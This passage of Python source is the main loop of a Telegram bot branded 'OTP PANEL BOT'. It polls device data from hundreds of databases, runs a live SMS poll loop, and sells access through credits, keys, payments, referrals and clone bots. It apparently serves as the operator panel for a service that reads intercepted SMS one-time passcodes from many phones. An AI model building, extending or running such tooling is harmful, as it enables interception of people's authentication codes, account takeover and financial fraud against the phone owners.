    """Independent background task to sync device cache across all 289 DBs every 5 minutes."""
    global first_run
    tlog("🌐 DB Cache Sync Engine Started in background...")
    while True:
        try:
            now_loop = time.time()
            dbs_to_poll = dict(DATABASES)
            for c_token, c_data in CLONES.items():
                if now_loop < c_data["expiry"] and c_data.get("custom_db"):
                    dbs_to_poll[f"C_{c_token[:6]}"] = c_data["custom_db"]

            sem = asyncio.Semaphore(15)
            async def sync_db(tag, url):
                async with sem:
                    try:
                        devs = await fetch_db_data(tag, url)
                        GLOBAL_DEVICE_CACHE[tag] = devs
                        for d in devs:
                            if d.id in ACTIVE_DEVICE_MAP:
                                ACTIVE_DEVICE_MAP[d.id] = d
                    except Exception:
                        GLOBAL_DEVICE_CACHE.setdefault(tag, [])
                    await asyncio.sleep(0.05)

            await asyncio.gather(*(sync_db(tag, url) for tag, url in dbs_to_poll.items()), return_exceptions=True)

            total_cached = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
            try:
                import pickle, shutil
                tmp_cache = f"{CACHE_FILE}.tmp"
                def _save_cache_on_disk():
                    with open(tmp_cache, "wb") as cf:
                        pickle.dump(GLOBAL_DEVICE_CACHE, cf, protocol=pickle.HIGHEST_PROTOCOL)
                    os.replace(tmp_cache, CACHE_FILE)
                _loop = asyncio.get_running_loop()
                await _loop.run_in_executor(None, _save_cache_on_disk)
            except Exception as e_save_cache:
                tlog(f"Cache save error: {e_save_cache}")

            global CACHED_ALL_DEVICES_TS, CACHED_FRESH_DEVICES_TS
            CACHED_ALL_DEVICES_TS = 0
            CACHED_FRESH_DEVICES_TS = 0

            if first_run:
                first_run = False
                tlog(f"✅ DB Cache initial sync complete! Cached {total_cached} devices across {len(GLOBAL_DEVICE_CACHE)} DBs.")
            else:
                tlog(f"🔄 DB Cache refreshed in background ({total_cached} devices).")
        except Exception as e:
            tlog(f"db_cache_sync_loop error: {e}")

        await asyncio.sleep(300.0)

# ═══════════════════════════════════════════════════════
#  MAIN ENTRY POINT
# ═══════════════════════════════════════════════════════

async def main_async() -> None:
    if not TOKEN: raise SystemExit("❌ TOKEN is missing!")

    print("═" * 56)
    print("  🤖 OTP PANEL BOT — SUPREME MASTER EDITION")
    print("  🚀 Features: 1000+ Concurrency, Lightning Fast")
    print("═" * 56)

    request = HTTPXRequest(
        connection_pool_size=1000,
        pool_timeout=60.0,
        connect_timeout=20.0,
        read_timeout=20.0,
        write_timeout=20.0,
    )
    app = (
        Application.builder()
        .token(TOKEN)
        .request(request)
        .concurrent_updates(True)
        .build()
    )

    global _main_app
    _main_app = app

    async def _cmd_devices(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="Devices List")

    async def _cmd_search(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="Search Number")

    async def _cmd_leaderboard(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="Leaderboard")

    async def _cmd_profile(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="My Profile")

    async def _cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        if update.effective_chat:
            pending_action.pop(update.effective_chat.id, None)
        await on_text(update, ctx, override_text="Admin Panel")

    async def _cmd_mydevices(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="My Devices")

    async def _cmd_refer(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="Refer & Earn")

    async def _cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        await on_text(update, ctx, override_text="/cancel")

    async def _cmd_preview_join(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not update.message: return
        chat_id = update.effective_chat.id
        if chat_id not in ADMIN_IDS and chat_id not in HIDDEN_ADMIN_IDS: return
        await send_join_prompt(update, True)

    app.add_handler(CommandHandler("start",   cmd_start))
    app.add_handler(CommandHandler(["previewjoin", "testverify", "previewfj"], _cmd_preview_join))
    app.add_handler(CommandHandler(["devices", "devs"], _cmd_devices))
    app.add_handler(CommandHandler(["mydevices", "mydevice"], _cmd_mydevices))
    app.add_handler(CommandHandler(["refer", "invite", "ref"], _cmd_refer))
    app.add_handler(CommandHandler(["search", "find"], _cmd_search))
    app.add_handler(CommandHandler(["leaderboard", "top"], _cmd_leaderboard))
    app.add_handler(CommandHandler(["profile", "me"], _cmd_profile))
    app.add_handler(CommandHandler(["admin", "panel"], _cmd_admin))
    app.add_handler(CommandHandler(["cancel"], _cmd_cancel))
    app.add_handler(CommandHandler(["status", "stats", "botstatus", "botstats"], cmd_stats))
    app.add_handler(CommandHandler(["gen", "generate", "genkey"], cmd_gen))
    app.add_handler(CommandHandler(["redeem", "key"], cmd_redeem))
    app.add_handler(CommandHandler(["user", "userinfo", "finduser", "searchuser"], cmd_searchuser))
    app.add_handler(CommandHandler(["clearref", "resetref", "delref", "removeref"], cmd_clearref))
    app.add_handler(CommandHandler(["setref", "setuserref"], cmd_setref))
    app.add_handler(CommandHandler(["addref", "giveref"], cmd_addref))
    app.add_handler(CommandHandler(["addrupees", "addcredit", "addmoney", "rupees", "credit"], cmd_addcredit))
    app.add_handler(CommandHandler(["clearcredit", "resetcredit", "clearrupees", "resetrupees"], cmd_clearcredit))
    app.add_handler(CommandHandler(["setcredit", "setrupees"], cmd_setcredit))
    app.add_handler(CommandHandler(["adddb", "addfirebase"], cmd_adddb))
    app.add_handler(CommandHandler(["addchannel", "channeladd"], cmd_addchannel))
    app.add_handler(CommandHandler(["delchannel", "removechannel", "remchannel"], cmd_delchannel))
    app.add_handler(CommandHandler("keys", cmd_keys))
    app.add_handler(CommandHandler("ban", cmd_ban))
    app.add_handler(CommandHandler("unban", cmd_unban))
    app.add_handler(CommandHandler(["freemode", "freebot"], cmd_freemode))
    app.add_handler(CommandHandler(["setreflimit", "setreferral", "setreferrallimit"], cmd_setreflimit))
    app.add_handler(CommandHandler(["setfreelimit", "setdailyfree", "dailyfreelimit"], cmd_setfreelimit))
    app.add_handler(CommandHandler(["broadcast", "bc"], cmd_broadcast))
    app.add_handler(CommandHandler(["settgsession", "settg", "tgsession"], cmd_settgsession))
    app.add_handler(CommandHandler(["cleartgsession", "cleartg"], cmd_cleartgsession))
    app.add_handler(CommandHandler(["disableapp", "disable"], lambda u, c: on_text(u, c, override_text=f"/disableapp {' '.join(c.args or [])}".strip())))
    app.add_handler(CommandHandler(["enableapp", "enable"], lambda u, c: on_text(u, c, override_text=f"/enableapp {' '.join(c.args or [])}".strip())))
    app.add_handler(CommandHandler(["stock", "services"], lambda u, c: on_text(u, c, override_text="/stock")))
    app.add_handler(CommandHandler(["promohub", "autopromo", "promo"], lambda u, c: on_text(u, c, override_text="/promohub")))
    app.add_handler(PreCheckoutQueryHandler(on_pre_checkout))
    app.add_handler(MessageHandler(filters.SUCCESSFUL_PAYMENT, on_successful_payment))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    ALL_MSG_FILTERS = (
        filters.TEXT
        | filters.PHOTO
        | filters.VIDEO
        | filters.AUDIO
        | filters.VOICE
        | filters.ANIMATION
        | filters.Sticker.ALL
        | filters.CAPTION
        | filters.FORWARDED
    )
    app.add_handler(MessageHandler(ALL_MSG_FILTERS & ~filters.COMMAND, on_text))
    app.add_error_handler(global_error_handler)

    _post_init_done = False
    async def post_init(application: Application) -> None:
        nonlocal _post_init_done
        if _post_init_done:
            return
        _post_init_done = True
        global BOT_USERNAME
        try:
            bot_me = await application.bot.get_me()
            if bot_me and bot_me.username:
                BOT_USERNAME = bot_me.username
                tlog(f"✅ Bot username dynamically set to: @{BOT_USERNAME}")
        except Exception as e:
            tlog(f"⚠️ Could not fetch bot username: {e}")

        load_data()
        asyncio.create_task(get_all_devices(TOKEN))

        for clone_token, c_data in list(CLONES.items()):
            if time.time() < c_data.get("expiry", 0):
                try:
                    tlog(f"Restarting clone bot: @{c_data.get('username')}")
                    clone_app = await start_clone_bot(clone_token)
                    CLONES[clone_token]["app"] = clone_app
                except Exception as e:
                    tlog(f"Failed to restart clone {clone_token}: {e}")

        asyncio.create_task(live_sms_poll_loop(application))
        asyncio.create_task(db_cache_sync_loop())
        asyncio.create_task(auto_save_loop())
        asyncio.create_task(initial_device_freshness_verifier())
        asyncio.create_task(auto_promo_background_loop(application))
        tlog("✅ Bot initialized successfully!")

    app.post_init = post_init

    await app.initialize()
    await post_init(app)
    await app.start()
    await app.updater.start_polling(drop_pending_updates=False, poll_interval=0.5)
    tlog("✅ Bot is running...")
    await asyncio.Event().wait()

def main() -> None:
    try:
        asyncio.run(main_async())
    except KeyboardInterrupt:
        pass
    except Exception as e:
        tlog(f"Bot stopped: {e}")

if __name__ == "__main__":
    main()
